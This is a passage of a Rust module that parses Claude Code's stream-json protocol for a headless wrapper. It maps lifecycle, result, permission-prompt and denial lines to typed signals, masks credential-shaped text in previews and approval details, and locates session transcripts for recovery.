//! Claude Code's stream-json protocol, as the headless wrapper speaks it.
//!
//! The wrapper runs one persistent `claude -p --input-format stream-json --output-format
//! stream-json --verbose` process. Each input is one `user` line carrying the caller's own
//! `uuid`; Claude Code answers with `command_lifecycle` lines (`queued`, `started`, `completed`,
//! `cancelled`) whose `command_uuid` is that ID, which is how a queue item settles on "the model
//! started it". Observed with Claude Code 2.1.310: an input sent mid-turn starts between tool
//! calls inside the running turn; inputs sent while idle run in order, one turn each;
//! `system/init` opens every turn; `result` closes it; an interrupt is a `control_request` that
//! ends the running input `cancelled` and the turn `error_during_execution`; `--resume` keeps
//! the session with stream-json input.
//!
//! Permission prompts (`#671 headless-approval-surface`): with `--permission-prompts host
//! --permission-prompt-tool stdio`, a tool call that needs approval arrives as a
//! `control_request` of subtype `can_use_tool` (`tool_name`, `input`, `description`,
//! `blocked_path`, `tool_use_id`, and for a hook's or classifier's `ask` a `decision_reason` with
//! its `decision_reason_type`), and the harness waits for a `control_response` whose `response`
//! is `{"behavior": "allow", "updatedInput": ...}` or `{"behavior": "deny", "message": ...}`.
//! A hook that refuses outright (exit 2, or `permissionDecision: deny`) never asks: its call ends
//! as an error `tool_result` whose `tool_result_meta` entry says `permission_decision: {decision:
//! reject, source: hook}`. A prompt the harness drops (its turn interrupted) is withdrawn with a
//! `control_cancel_request` naming its `request_id`. Observed with Claude Code 2.1.310.
//!
//! This module only translates. It holds no state and does no I/O except reading a transcript
//! during recovery.

use std::fs::File;
use std::io::{BufRead, BufReader};
use std::path::{Path, PathBuf};

use serde_json::{json, Value};

use super::adapter::{effective_env_os, TranscriptVerdict};
use super::events::{excerpt, SUMMARY_BYTES};
use super::reply::{self, ReplyCall};

/// Most lines of a tool result kept as its preview.
pub const PREVIEW_LINES: usize = 8;
/// Longest line of a tool result preview, in bytes.
pub const PREVIEW_LINE_BYTES: usize = 200;

/// Longest denial or refusal text kept in an event, in bytes.
pub const DENIAL_BYTES: usize = 4000;
/// Longest call detail a permission prompt shows the owner, in bytes.
pub const DETAIL_BYTES: usize = 3000;

/// Lowest Claude Code version the wrapper was tested with.
pub const TESTED_VERSION: &str = "2.1.310";

/// One input's lifecycle state, from `command_lifecycle`.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum InputState {
    /// The harness holds the input; the model has not seen it.
    Queued,
    /// The model has the input in context.
    Started,
    /// The input's turn finished.
    Completed,
    /// The input was dropped (before it started) or its turn interrupted (after).
    Cancelled,
    /// The harness admitted a command that is not a turn (#3091: Muse
    /// `session/compact`). Its queue item is processed, but no turn
    /// began and the request ID names no running turn.
    Admitted,
}

/// A typed turn failure (#3091 headless-muse-honesty): the class a
/// caller may branch on, the harness's own open `kind`, and the detail
/// its wire carried. Nothing here is parsed back out of `message`
/// except an HTTP status Muse spells `API error NNN`, the same
/// reading the TUI journal applies; a quota is present exactly when
/// the harness said so, never because the text mentions one.
#[derive(Clone, Debug, PartialEq)]
pub struct TurnFailure {
    /// Stable class: `quota`, `rate_limit`, `provider`, `context`,
    /// `auth`, `model`, `host_death`, or the wire kind unchanged.
    pub class: String,
    /// The harness's open failure kind, when it gave one.
    pub kind: Option<String>,
    /// Bounded, masked failure text.
    pub message: String,
    /// Whether the harness judged the same input worth resubmitting.
    pub retryable: Option<bool>,
    /// HTTP status the message named, when it named one.
    pub http_status: Option<u64>,
    /// Typed quota detail (`limitKind`, `resetsAtMs`), verbatim.
    pub quota: Option<Value>,
    /// `Some(true)` when the provider refused the request; absence
    /// proves nothing, so the wire's never-false flag stays optional.
    pub request_denied: Option<bool>,
}

impl TurnFailure {
    /// The event-log form: absent detail stays absent.
    #[must_use]
    pub fn to_json(&self) -> Value {
        let mut value = json!({"class": self.class, "message": self.message});
        if let Some(kind) = &self.kind {
            value["kind"] = json!(kind);
        }
        if let Some(retryable) = self.retryable {
            value["retryable"] = json!(retryable);
        }
        if let Some(status) = self.http_status {
            value["http_status"] = json!(status);
        }
        if let Some(quota) = &self.quota {
            value["quota"] = quota.clone();
        }
        if let Some(denied) = self.request_denied {
            value["request_denied"] = json!(denied);
        }
        value
    }
}

/// Why the harness refused to admit one input at all (#3154
/// headless-muse-workspace-roots): the protocol error, kept whole
/// enough to diagnose from. A refusal is not a cancellation. The
/// harness never took the input, so nothing about it is ambiguous,
/// and the wire says whether offering it again can succeed; the
/// wrapper used to drop all of this and retry a non-retryable
/// refusal every two seconds, forever, with the reason lost.
#[derive(Clone, Debug, PartialEq)]
pub struct InputRefusal {
    /// The protocol error code, when the wire gave one.
    pub code: Option<i64>,
    /// The harness's open error kind, bounded at ingestion.
    pub kind: Option<String>,
    /// The failure detail vocabulary (`session_id_conflict`, ...),
    /// bounded at ingestion.
    pub reason: Option<String>,
    /// Bounded, masked refusal text. Display only: clients branch on
    /// the code and kind, never on this.
    pub message: String,
    /// Whether offering the same input again can succeed, resolved
    /// by the adapter from the wire's own flag or its error table.
    pub retryable: bool,
    /// Where `retryable` came from: `wire`, `error_table`, or
    /// `no_default` (bounded retries, because a code the table
    /// doesn't judge, or one this adapter has never seen, proves
    /// neither side).
    pub retryable_basis: String,
    /// The remaining scalar detail the error carried, bounded and
    /// masked, absent when it carried none.
    pub detail: Option<Value>,
}

impl InputRefusal {
    /// The event-log and queue-item form: absent detail stays absent.
    #[must_use]
    pub fn to_json(&self) -> Value {
        let mut value = json!({
            "message": self.message,
            "retryable": self.retryable,
            "retryable_basis": self.retryable_basis,
        });
        if let Some(code) = self.code {
            value["code"] = json!(code);
        }
        if let Some(kind) = &self.kind {
            value["kind"] = json!(kind);
        }
        if let Some(reason) = &self.reason {
            value["reason"] = json!(reason);
        }
        if let Some(detail) = &self.detail {
            value["detail"] = detail.clone();
        }
        value
    }

    /// One line naming the whole refusal, for `delivery_error` and
    /// the quarantine sidecar: a reader who never opens the event
    /// log still learns what the harness said.
    #[must_use]
    pub fn summary(&self) -> String {
        let mut parts = vec!["the harness refused the input".to_owned()];
        if let Some(code) = self.code {
            parts.push(format!("code {code}"));
        }
        if let Some(kind) = &self.kind {
            parts.push(kind.clone());
        }
        if let Some(reason) = &self.reason {
            parts.push(format!("reason {reason}"));
        }
        parts.push(
            if self.retryable {
                "retryable"
            } else {
                "not retryable"
            }
            .to_owned(),
        );
        if self.message.is_empty() {
            parts.join(" · ")
        } else {
            format!("{}: {}", parts.join(" · "), self.message)
        }
    }
}

/// What one stream-json line means to the wrapper.
#[derive(Clone, Debug, PartialEq)]
pub enum Signal {
    /// An input changed state.
    Input {
        /// The caller's input UUID.
        uuid: String,
        /// Its new state.
        state: InputState,
    },
    /// The harness refused to admit an input (#3154): a protocol
    /// error answering the input itself, so it never queued, never
    /// started, and was never seen. Distinct from a cancellation,
    /// which is the harness dropping an input it had taken.
    InputRefused {
        /// The caller's input UUID.
        uuid: String,
        /// Why, typed, with whether a retry can succeed.
        refusal: InputRefusal,
    },
    /// A turn's opening `system/init`.
    Init {
        /// Harness version.
        version: String,
        /// Model in use.
        model: String,
        /// Permission mode in force.
        permission_mode: String,
        /// Session identifier.
        session: String,
        /// Number of tools offered to the model.
        tools: usize,
        /// The workspace the harness itself reported for the session
        /// (#3154), `None` when it reported none. Recorded rather
        /// than discarded: an idle lane with no workspace looked
        /// healthy in every other field, and this is the one that
        /// says why it could do no work.
        workspace_root: Option<String>,
    },
    /// Final prose of one assistant message block.
    Text(String),
    /// The model called a tool.
    ToolStarted {
        /// Tool call identifier.
        id: String,
        /// Tool name.
        tool: String,
        /// Bounded, masked summary of the call.
        summary: String,
        /// The message the call sends, when it is a recognised reply or send command.
        reply: Option<ReplyCall>,
    },
    /// A tool call returned.
    ToolCompleted {
        /// Tool call identifier.
        id: String,
        /// False when the result is marked as an error.
        ok: bool,
        /// Size of the result text, in bytes.
        bytes: usize,
        /// The first lines of the result text, bounded and masked ([`output_preview`]).
        preview: Vec<String>,
        /// Number of lines in the result text.
        lines: usize,
        /// Why the call never ran, when the harness or a hook refused it.
        denial: Option<Denial>,
    },
    /// The harness asks whether a tool call may run, and waits for the answer.
    PermissionRequest(Box<PermissionRequest>),
    /// The harness withdrew a permission prompt it asked, unanswered.
    PermissionCancelled {
        /// The withdrawn request's identifier.
        request_id: String,
    },
    /// A control request the wrapper does not serve; it is answered with an error.
    UnknownControlRequest {
        /// The request's identifier.
        request_id: String,
        /// Its subtype.
        subtype: String,
    },
    /// The turn ended.
    Result {
        /// The exact turn the harness named, when its wire names one
        /// (#3091). A completion naming another turn must not end the
        /// turn the wrapper is tracking; `None` is a harness that
        /// names none (Claude stream-json), never an invented ID.
        turn_id: Option<String>,
        /// `success`, `error_during_execution`, or another harness subtype.
        subtype: String,
        /// Wall time of the turn in milliseconds.
        duration_ms: Option<u64>,
        /// Token usage of the turn.
        usage: Value,
        /// Cost of the turn in US dollars, when reported.
        cost_usd: Option<f64>,
        /// Refused tool calls: `(tool, summary, tool_use_id)`.
        denials: Vec<(String, String, String)>,
        /// Why the turn failed, typed, when the wire said (#3091).
        failure: Option<TurnFailure>,
    },
    /// Compaction began.
    CompactStarted,
    /// Compaction finished.
    CompactCompleted {
        /// `manual` or `auto`.
        trigger: String,
        /// Tokens before.
        pre_tokens: Option<u64>,
        /// Tokens after.
        post_tokens: Option<u64>,
    },
    /// The answer to one of the wrapper's control requests.
    ControlResponse {
        /// The request identifier the wrapper chose.
        request_id: String,
        /// The response body, null when the harness refused.
        body: Value,
        /// The harness's refusal, verbatim, when it refused (#3091):
        /// a caller must never read a refusal as a success.
        error: Option<Value>,
    },
    /// A permission prompt was decided somewhere else (the harness's
    /// own judge, a policy, another surface): settle it locally without
    /// answering again.
    PermissionResolved {
        /// The prompt's request identifier.
        request_id: String,
        /// The decision that landed: `approved`, `denied`, or another
        /// harness decision string.
        decision: String,
    },
    /// A held prompt's decision stage or offered choices changed
    /// (a multi-stage approval advancing): update what an answer names.
    PermissionUpdated {
        /// The prompt's request identifier.
        request_id: String,
        /// The requirement the next decision must target.
        requirement: Option<Value>,
        /// The choices now offered, `(id, decision, scope)`.
        choices: Vec<(String, String, String)>,
    },
    /// Opening the recorded session failed; the wrapper logs it and
    /// restarts the harness, whose next handshake corrects course.
    SessionOpenFailed {
        /// Why the open failed, for the event log.
        message: String,
    },
    /// The harness on the wire is not the build the adapter was pinned
    /// against; the wrapper logs it and carries on (warn, never refuse).
    VersionMismatch {
        /// The harness build the adapter was tested with.
        expected: String,
        /// The harness build that answered.
        actual: String,
    },
    /// A session setting the wrapper applied after the session opened
    /// (a standing reasoning effort, an approval mode after a resume) was
    /// refused; the wrapper logs it and carries on, never restarting.
    SessionConfigFailed {
        /// Which setting: `reasoning_effort` or `approval_mode`.
        setting: String,
        /// Why it was refused, for the event log.
        message: String,
    },
}

/// Why a tool call never ran.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Denial {
    /// Who refused it: `hook`, `approval` (an answer to the wrapper's prompt), `no-approval-surface`
    /// (nobody could be asked), or the harness's own `permission_decision.source`.
    pub source: String,
    /// The refusal text the model got, masked and bounded ([`DENIAL_BYTES`]), lines kept.
    pub reason: String,
}

/// One `can_use_tool` permission prompt.
#[derive(Clone, Debug, PartialEq)]
pub struct PermissionRequest {
    /// The harness's request identifier, echoed in the answer.
    pub request_id: String,
    /// Tool name.
    pub tool: String,
    /// The call's input, returned unchanged as `updatedInput` when it is approved.
    pub input: Value,
    /// Bounded, masked summary of the call ([`tool_summary`]).
    pub summary: String,
    /// What the call would do, for the owner to judge ([`approval_detail`]).
    pub detail: String,
    /// Whether `detail` shows the whole call, unmasked and uncut.
    pub complete: bool,
    /// The hook's or classifier's reason for asking, or the harness's description of the call.
    pub reason: String,
    /// What asked: `hook`, `classifier`, ..., or `rule` when the harness gave no reason type.
    pub reason_type: String,
    /// The path outside the allowed directories that made it ask, if any.
    pub blocked_path: Option<String>,
    /// The tool call identifier.
    pub tool_use_id: String,
    /// The approval stage a decision must target, for harnesses whose
    /// answer names one (Muse's `currentRequirementId`); echoed unchanged
    /// in the answer. Claude's protocol has no such stage.
    pub requirement: Option<Value>,
    /// The choices the harness offered, `(id, decision, scope)`, for
    /// harnesses whose answer picks one (Muse's `availableChoices`).
    pub choices: Vec<(String, String, String)>,
    /// The transport's per-connection request handle, when it differs
    /// from `request_id` (Muse's JSON-RPC request id, answered with a
    /// presentation receipt while the decision travels separately).
    pub wire_id: Option<String>,
}

/// Stream-json framing, factored into a shared crate (`#1331 claude-session-summarizer`);
/// re-exported so every existing call site keeps its path and meaning.
pub use claude_stream_session::protocol::{
    asks_wrapper, control_error_line, effective_arguments, input_line, interrupt_line, is_uuid,
    permission_answer_line, prompts_target, protocol_arguments, random_uuid, validate_arguments,
    RESERVED_ARGUMENTS,
};

/// Replace values that look like credentials in `text`: the word after `Bearer `, and the value
/// after a `key=`, `key: ` or `--key ` whose name mentions a token, secret, password or key.
#[must_use]
pub fn mask_secrets(text: &str) -> String {
    const NAMES: [&str; 6] = ["token", "secret", "password", "passwd", "apikey", "api_key"];
    let words: Vec<&str> = text.split(' ').collect();
    let mut masked = Vec::with_capacity(words.len());
    let mut hide_next = false;
    for word in words {
        if hide_next && !word.is_empty() {
            masked.push("***".to_owned());
            hide_next = false;
            continue;
        }
        let lower = word.to_ascii_lowercase();
        let sensitive = NAMES.iter().any(|name| lower.contains(name)) || lower == "bearer";
        if sensitive {
            if let Some(position) = word.find(['=', ':']) {
                if position + 1 < word.len() {
                    masked.push(format!("{}***", &word[..=position]));
                    continue;
                }
                hide_next = true;
            } else if lower == "bearer" || lower.starts_with("--") {
                hide_next = true;
            }
        }
        masked.push(word.to_owned());
    }
    masked.join(" ")
}

/// A one-line, bounded, masked summary of a tool call: the command, path, pattern or
/// description it was given.
#[must_use]
pub fn tool_summary(tool: &str, input: &Value) -> String {
    let field = match tool {
        "Bash" => "command",
        "Read" | "Write" | "Edit" | "NotebookEdit" => "file_path",
        "Grep" | "Glob" => "pattern",
        "Task" | "Agent" => "description",
        "WebFetch" => "url",
        "WebSearch" => "query",
        _ => "",
    };
    let raw = input
        .get(field)
        .and_then(Value::as_str)
        .map(str::to_owned)
        .or_else(|| {
            input.as_object().and_then(|object| {
                object
                    .values()
                    .find_map(|value| value.as_str().map(str::to_owned))
            })
        })
        .unwrap_or_default();
    let flat: String = raw
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect();
    excerpt(&mask_secrets(flat.trim()), SUMMARY_BYTES)
}

/// `word` looks like a credential: a known token prefix, a private-key armour line, or a long
/// run of base64 or URL-safe characters that mixes upper case, lower case and digits (so Git
/// object names and other lower-case hex stay readable).
fn credential_shaped(word: &str) -> bool {
    const PREFIXES: [&str; 10] = [
        "ghp_",
        "gho_",
        "ghs_",
        "ghu_",
        "github_pat_",
        "sk-",
        "xoxb-",
        "xoxp-",
        "AKIA",
        "eyJ",
    ];
    let trimmed = word.trim_matches(|c: char| matches!(c, '"' | '\'' | ',' | ';' | '(' | ')'));
    if PREFIXES
        .iter()
        .any(|prefix| trimmed.starts_with(prefix) && trimmed.len() >= prefix.len() + 12)
    {
        return true;
    }
    trimmed.len() >= 32
        && trimmed
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=' | '_' | '-'))
        && trimmed.chars().any(|c| c.is_ascii_uppercase())
        && trimmed.chars().any(|c| c.is_ascii_lowercase())
        && trimmed.chars().any(|c| c.is_ascii_digit())
}

/// One line of tool output made safe to keep: [`mask_secrets`], then every credential-shaped
/// word replaced by `***`.
#[must_use]
pub fn mask_output_line(line: &str) -> String {
    mask_secrets(line)
        .split(' ')
        .map(|word| if credential_shaped(word) { "***" } else { word })
        .collect::<Vec<_>>()
        .join(" ")
}

fn content_text(content: &Value) -> String {
    match content {
        Value::String(text) => text.clone(),
        Value::Array(blocks) => blocks
            .iter()
            .filter_map(|block| block.get("text").and_then(Value::as_str))
            .collect::<Vec<_>>()
            .join("\n"),
        _ => String::new(),
    }
}

/// The first `max_lines` lines of a tool result, each cut to [`PREVIEW_LINE_BYTES`] and masked
/// ([`mask_output_line`]), and the result's total line count. Trailing blank lines are not
/// counted; once a private key's armour appears, the rest of the preview is withheld.
#[must_use]
pub fn output_preview(text: &str, max_lines: usize) -> (Vec<String>, usize) {
    let text = text.trim_end();
    if text.is_empty() {
        return (Vec::new(), 0);
    }
    let total = text.lines().count();
    let mut preview = Vec::new();
    for line in text.lines().take(max_lines) {
        if line.contains("PRIVATE KEY-----") {
            preview.push("*** (private key withheld)".to_owned());
            break;
        }
        let flat: String = line
            .chars()
            .map(|c| if c == '\t' { ' ' } else { c })
            .filter(|c| !c.is_control())
            .collect();
        preview.push(excerpt(
            &mask_output_line(flat.trim_end()),
            PREVIEW_LINE_BYTES,
        ));
    }
    (preview, total)
}

/// What a call the owner is asked to approve would do: a shell command whole, otherwise the
/// call's input as indented JSON (so an edit shows its file and its text), with line breaks
/// and tabs kept, other control characters dropped, credential-shaped words masked
/// ([`mask_output_line`]) and the whole bounded by [`DETAIL_BYTES`]. The flag is false when
/// masking changed anything or the text was cut: then the owner cannot see the exact call, and
/// a chat approval is refused ([`super::approval`]).
#[must_use]
pub fn approval_detail(tool: &str, input: &Value) -> (String, bool) {
    let text = (tool == "Bash")
        .then(|| input.get("command").and_then(Value::as_str))
        .flatten()
        .map_or_else(
            || serde_json::to_string_pretty(input).unwrap_or_default(),
            str::to_owned,
        );
    let clean: String = text
        .chars()
        .filter(|c| matches!(c, '\n' | '\t') || !c.is_control())
        .collect();
    let masked = clean
        .lines()
        .map(|line| {
            if line.contains("PRIVATE KEY-----") {
                "*** (private key withheld)".to_owned()
            } else {
                mask_output_line(line)
            }
        })
        .collect::<Vec<_>>()
        .join("\n");
    let whole = masked == clean.trim_end_matches('\n') && clean.len() <= DETAIL_BYTES;
    (excerpt(&masked, DETAIL_BYTES), whole && clean == text)
}

/// A refusal's text made safe to keep: every line masked ([`mask_output_line`]), control
/// characters other than line breaks dropped, the whole bounded by [`DENIAL_BYTES`]; once a
/// private key's armour appears, the rest is withheld.
#[must_use]
pub fn denial_text(text: &str) -> String {
    let mut kept = Vec::new();
    for line in text.trim_end().lines() {
        if line.contains("PRIVATE KEY-----") {
            kept.push("*** (private key withheld)".to_owned());
            break;
        }
        let flat: String = line
            .chars()
            .map(|c| if c == '\t' { ' ' } else { c })
            .filter(|c| !c.is_control())
            .collect();
        kept.push(mask_output_line(flat.trim_end()));
    }
    excerpt(&kept.join("\n"), DENIAL_BYTES)
}

/// Text that Claude Code gives a call it refused without running it, when `tool_result_meta`
/// does not say so (an older harness): the source it implies.
fn denial_source_from_text(text: &str) -> Option<&'static str> {
    let text = text.trim_start();
    if text.starts_with("Permission for this tool use was denied. It requires approval, and this session has no approval surface") {
        Some("no-approval-surface")
    } else if text.starts_with("PreToolUse:") && text.contains("hook error") {
        Some("hook")
    } else if text.starts_with("Permission for this tool use was denied")
        || text.starts_with("Permission to use ")
    {
        Some("permission")
    } else {
        None
    }
}

/// Why the error result of call `id` never ran, from the line's `tool_result_meta` (or, without
/// one, its text): `None` for a call that ran and failed.
fn denial_of(line: &Value, id: &str, text: &str) -> Option<Denial> {
    let meta = line
        .get("tool_result_meta")
        .and_then(Value::as_array)
        .and_then(|entries| {
            entries
                .iter()
                .find(|entry| entry.get("id").and_then(Value::as_str) == Some(id))
        });
    let source = match meta.and_then(|entry| entry.get("permission_decision")) {
        Some(decision) if decision.get("decision").and_then(Value::as_str) == Some("reject") => {
            match decision.get("source").and_then(Value::as_str).unwrap_or("") {
                // The model sees `user_reject` when the wrapper's prompt was answered no.
                "user_reject" | "user_temporary" | "user_permanent" => "approval".to_owned(),
                "" => denial_source_from_text(text)
                    .unwrap_or("permission")
                    .to_owned(),
                other => other.to_owned(),
            }
        }
        Some(_) => return None,
        None => denial_source_from_text(text)?.to_owned(),
    };
    Some(Denial {
        source,
        reason: denial_text(text),
    })
}

fn content_bytes(content: &Value) -> usize {
    match content {
        Value::String(text) => text.len(),
        Value::Array(blocks) => blocks
            .iter()
            .map(|block| {
                block
                    .get("text")
                    .and_then(Value::as_str)
                    .map_or(0, str::len)
            })
            .sum(),
        _ => 0,
    }
}

/// Translate one stream-json line. Messages from sub-agents (`parent_tool_use_id` set) and
/// lines the wrapper does not use translate to nothing.
#[must_use]
pub fn parse(line: &Value) -> Vec<Signal> {
    let kind = line.get("type").and_then(Value::as_str).unwrap_or("");
    let subtype = line.get("subtype").and_then(Value::as_str).unwrap_or("");
    let text = |key: &str| {
        line.get(key)
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_owned()
    };
    let nested = !line.get("parent_tool_use_id").is_none_or(Value::is_null);
    match (kind, subtype) {
        ("command_lifecycle", _) => {
            let state = match line.get("state").and_then(Value::as_str) {
                Some("queued") => InputState::Queued,
                Some("started") => InputState::Started,
                Some("completed") => InputState::Completed,
                Some("cancelled") => InputState::Cancelled,
                _ => return Vec::new(),
            };
            vec![Signal::Input {
                uuid: text("command_uuid"),
                state,
            }]
        }
        ("system", "init") => vec![Signal::Init {
            version: text("claude_code_version"),
            model: text("model"),
            permission_mode: text("permissionMode"),
            session: text("session_id"),
            tools: line
                .get("tools")
                .and_then(Value::as_array)
                .map_or(0, Vec::len),
            workspace_root: Some(text("cwd")).filter(|cwd| !cwd.is_empty()),
        }],
        ("system", "status")
            if line.get("status").and_then(Value::as_str) == Some("compacting") =>
        {
            vec![Signal::CompactStarted]
        }
        ("system", "compact_boundary") => {
            let metadata = line.get("compact_metadata").unwrap_or(line);
            let number = |key: &str| {
                metadata
                    .get(key)
                    .and_then(Value::as_u64)
                    .or_else(|| line.get(key).and_then(Value::as_u64))
            };
            vec![Signal::CompactCompleted {
                trigger: metadata
                    .get("trigger")
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .to_owned(),
                pre_tokens: number("pre_tokens"),
                post_tokens: number("post_tokens"),
            }]
        }
        ("assistant", _) if !nested => line
            .pointer("/message/content")
            .and_then(Value::as_array)
            .map(|blocks| {
                blocks
                    .iter()
                    .filter_map(|block| match block.get("type").and_then(Value::as_str) {
                        Some("text") => block
                            .get("text")
                            .and_then(Value::as_str)
                            .filter(|text| !text.trim().is_empty())
                            .map(|text| Signal::Text(text.to_owned())),
                        Some("tool_use") => {
                            let tool = block
                                .get("name")
                                .and_then(Value::as_str)
                                .unwrap_or("")
                                .to_owned();
                            let input = block.get("input").unwrap_or(&Value::Null);
                            let reply = (tool == "Bash")
                                .then(|| input.get("command").and_then(Value::as_str))
                                .flatten()
                                .and_then(reply::detect)
                                .map(|mut call| {
                                    call.text = call.text.map(|text| {
                                        text.lines()
                                            .map(mask_secrets)
                                            .collect::<Vec<_>>()
                                            .join("\n")
                                    });
                                    call
                                });
                            Some(Signal::ToolStarted {
                                id: block
                                    .get("id")
                                    .and_then(Value::as_str)
                                    .unwrap_or("")
                                    .to_owned(),
                                summary: tool_summary(&tool, input),
                                tool,
                                reply,
                            })
                        }
                        _ => None,
                    })
                    .collect()
            })
            .unwrap_or_default(),
        ("user", _) if !nested => line
            .pointer("/message/content")
            .and_then(Value::as_array)
            .map(|blocks| {
                blocks
                    .iter()
                    .filter(|block| {
                        block.get("type").and_then(Value::as_str) == Some("tool_result")
                    })
                    .map(|block| {
                        let content = block.get("content").unwrap_or(&Value::Null);
                        let text = content_text(content);
                        let (preview, lines) = output_preview(&text, PREVIEW_LINES);
                        let id = block
                            .get("tool_use_id")
                            .and_then(Value::as_str)
                            .unwrap_or("")
                            .to_owned();
                        let ok = block.get("is_error").and_then(Value::as_bool) != Some(true);
                        let denial = if ok {
                            None
                        } else {
                            denial_of(line, &id, &text)
                        };
                        Signal::ToolCompleted {
                            id,
                            ok,
                            bytes: content_bytes(content),
                            preview,
                            lines,
                            denial,
                        }
                    })
                    .collect()
            })
            .unwrap_or_default(),
        ("result", _) => {
            let cost_usd = line
                .get("model_usage_since_last_result")
                .and_then(Value::as_object)
                .map(|models| {
                    models
                        .values()
                        .filter_map(|model| model.get("costUSD").and_then(Value::as_f64))
                        .sum()
                });
            let denials = line
                .get("permission_denials")
                .and_then(Value::as_array)
                .map(|denials| {
                    denials
                        .iter()
                        .map(|denial| {
                            let tool = denial
                                .get("tool_name")
                                .and_then(Value::as_str)
                                .unwrap_or("")
                                .to_owned();
                            let summary = tool_summary(
                                &tool,
                                denial.get("tool_input").unwrap_or(&Value::Null),
                            );
                            let id = denial
                                .get("tool_use_id")
                                .and_then(Value::as_str)
                                .unwrap_or("")
                                .to_owned();
                            (tool, summary, id)
                        })
                        .collect()
                })
                .unwrap_or_default();
            vec![Signal::Result {
                turn_id: None,
                subtype: subtype.to_owned(),
                duration_ms: line.get("duration_ms").and_then(Value::as_u64),
                usage: line.get("usage").cloned().unwrap_or(Value::Null),
                cost_usd,
                denials,
                // Stream-json names no typed turn failure this adapter
                // has observed; inventing a class from prose would be
                // the dishonesty #3091 removes elsewhere.
                failure: None,
            }]
        }
        ("control_request", _) => {
            let request_id = text("request_id");
            let request = line.get("request").unwrap_or(&Value::Null);
            let field = |key: &str| {
                request
                    .get(key)
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .to_owned()
            };
            match request.get("subtype").and_then(Value::as_str).unwrap_or("") {
                "can_use_tool" => {
                    let tool = field("tool_name");
                    let input = request.get("input").cloned().unwrap_or(Value::Null);
                    let reason = [field("decision_reason"), field("description")]
                        .into_iter()
                        .find(|reason| !reason.trim().is_empty())
                        .unwrap_or_default();
                    let reason_type = match field("decision_reason_type") {
                        kind if kind.is_empty() => "rule".to_owned(),
                        kind => kind,
                    };
                    let (detail, complete) = approval_detail(&tool, &input);
                    vec![Signal::PermissionRequest(Box::new(PermissionRequest {
                        request_id,
                        summary: tool_summary(&tool, &input),
                        detail,
                        complete,
                        tool,
                        input,
                        reason: denial_text(&reason),
                        reason_type,
                        blocked_path: request
                            .get("blocked_path")
                            .and_then(Value::as_str)
                            .map(str::to_owned),
                        tool_use_id: field("tool_use_id"),
                        requirement: None,
                        choices: Vec::new(),
                        wire_id: None,
                    }))]
                }
                subtype => vec![Signal::UnknownControlRequest {
                    request_id,
                    subtype: subtype.to_owned(),
                }],
            }
        }
        ("control_cancel_request", _) => vec![Signal::PermissionCancelled {
            request_id: text("request_id"),
        }],
        ("control_response", _) => {
            let response = line.get("response").cloned().unwrap_or(Value::Null);
            // Only the observed `success` subtype is a success; a
            // missing subtype is a malformed answer, not an `ok`,
            // and any other answer is a refusal kept verbatim
            // (#3091).
            let refused = response.get("subtype").and_then(Value::as_str) != Some("success");
            vec![Signal::ControlResponse {
                request_id: response
                    .get("request_id")
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .to_owned(),
                error: refused.then(|| response.clone()),
                body: if refused { Value::Null } else { response },
            }]
        }
        _ => Vec::new(),
    }
}

/// Claude Code's transcript of `session` begun in `cwd`: `<config>/projects/<cwd with every
/// character other than an ASCII letter or digit replaced by '-'>/<session>.jsonl`, where
/// `<config>` is `$CLAUDE_CONFIG_DIR` or `~/.claude`.
#[must_use]
pub fn transcript_path(cwd: &Path, session: &str, config: &Path) -> PathBuf {
    // The harness records the working directory the kernel reports for
    // it, with symlinks resolved; encode the same spelling or recovery
    // reads a project directory the harness never wrote (#2668 review).
    let cwd = std::fs::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
    let encoded: String = cwd
        .to_string_lossy()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
        .collect();
    config
        .join("projects")
        .join(encoded)
        .join(format!("{session}.jsonl"))
}

/// Claude Code's configuration directory for this process.
#[must_use]
pub fn config_directory() -> Option<PathBuf> {
    config_directory_in(&[], &[])
}

/// [`config_directory`] under a launch environment (`environment`
/// entries, then `unset_env` removals, over this process's values).
#[must_use]
pub fn config_directory_in(environment: &[String], unset_env: &[String]) -> Option<PathBuf> {
    effective_env_os("CLAUDE_CONFIG_DIR", environment, unset_env)
        .filter(|value| !value.is_empty())
        .map(PathBuf::from)
        .or_else(|| {
            effective_env_os("HOME", environment, unset_env)
                .map(|home| PathBuf::from(home).join(".claude"))
        })
}

/// Whether the transcript at `path` proves that the model received input `uuid`: a `user` entry
/// with that `uuid` (an input sent while idle), or a `queued_command` attachment with that
/// `source_uuid` (an input absorbed mid-turn). A lone queue operation is not proof.
#[must_use]
pub fn transcript_received(path: &Path, uuid: &str) -> bool {
    let Ok(file) = File::open(path) else {
        return false;
    };
    for line in BufReader::new(file).lines() {
        let Ok(line) = line else { return false };
        if !line.contains(uuid) {
            continue;
        }
        let Ok(entry) = serde_json::from_str::<Value>(&line) else {
            continue;
        };
        let user = entry.get("type").and_then(Value::as_str) == Some("user")
            && entry.get("uuid").and_then(Value::as_str) == Some(uuid);
        let attachment = entry.get("attachment");
        let absorbed = attachment.is_some_and(|attachment| {
            attachment.get("type").and_then(Value::as_str) == Some("queued_command")
                && attachment.get("source_uuid").and_then(Value::as_str) == Some(uuid)
        });
        if user || absorbed {
            return true;
        }
    }
    false
}

/// What the transcript proves about input `uuid` with queue `text`, in
/// one scan (#2668). Absence is stricter than [`transcript_received`]'s
/// turn matching on purpose: any record naming the input id defeats it,
/// and so does a `queue-operation` `enqueue` record at or after the
/// write: real enqueue records carry `{timestamp, sessionId}` and, for
/// interactively queued text, `content` — never an input id (only
/// `remove` carries `commandUuid`) — and headless (`sdk-cli`) enqueues
/// mostly have no content at all, so the record's timestamp against
/// `written_at` is the attribution available; unknown ordering fails
/// closed. A missing transcript proves
/// absence: its path is deterministic for the session, the wrapper
/// refuses a second writer on the session, and only a harness that
/// started a turn creates the file. Any other read error proves nothing.
#[must_use]
pub fn transcript_verdict(
    path: &Path,
    uuid: &str,
    text: &str,
    written_at: Option<f64>,
) -> TranscriptVerdict {
    if uuid.is_empty() {
